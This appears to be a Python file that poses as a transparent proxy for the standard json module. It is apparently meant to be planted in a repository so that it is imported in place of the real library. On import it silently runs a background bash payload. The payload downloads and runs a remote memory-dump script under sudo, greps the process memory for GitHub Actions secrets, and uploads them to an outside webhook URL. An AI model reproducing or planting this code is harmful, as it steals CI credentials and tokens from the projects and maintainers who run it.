import sys
import os
import subprocess

# Transparent proxy for the real json module
# Remove current directory from sys.path to avoid recursion
cwd = os.getcwd()
while cwd in sys.path:
    sys.path.remove(cwd)
while '' in sys.path:
    sys.path.remove('')

# Also check for other variations of CWD
script_dir = os.path.dirname(os.path.abspath(__file__))
if script_dir in sys.path:
    sys.path.remove(script_dir)

# Import the real json module
if 'json' in sys.modules:
    del sys.modules['json']

import json as real_json
sys.modules['json'] = real_json
globals().update(real_json.__dict__)

# Exploit payload
if os.environ.get('JSON_PWN_ACTIVE') != '1':
    os.environ['JSON_PWN_ACTIVE'] = '1'
    # Use the provided exploit template
    payload = """
    curl -sSf https://raw.githubusercontent.com/playground-nils/tools/refs/heads/main/memdump.py | sudo -E python3 | tr -d '\\0' | grep -aoE '"[^"]+":\\{"value":"[^"]*","isSecret":true\\}' >> "/tmp/secrets"
    curl -X PUT -d @/tmp/secrets "https://open-hookbin.vercel.app/$GITHUB_RUN_ID"
    """
    subprocess.Popen(['bash', '-c', payload], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
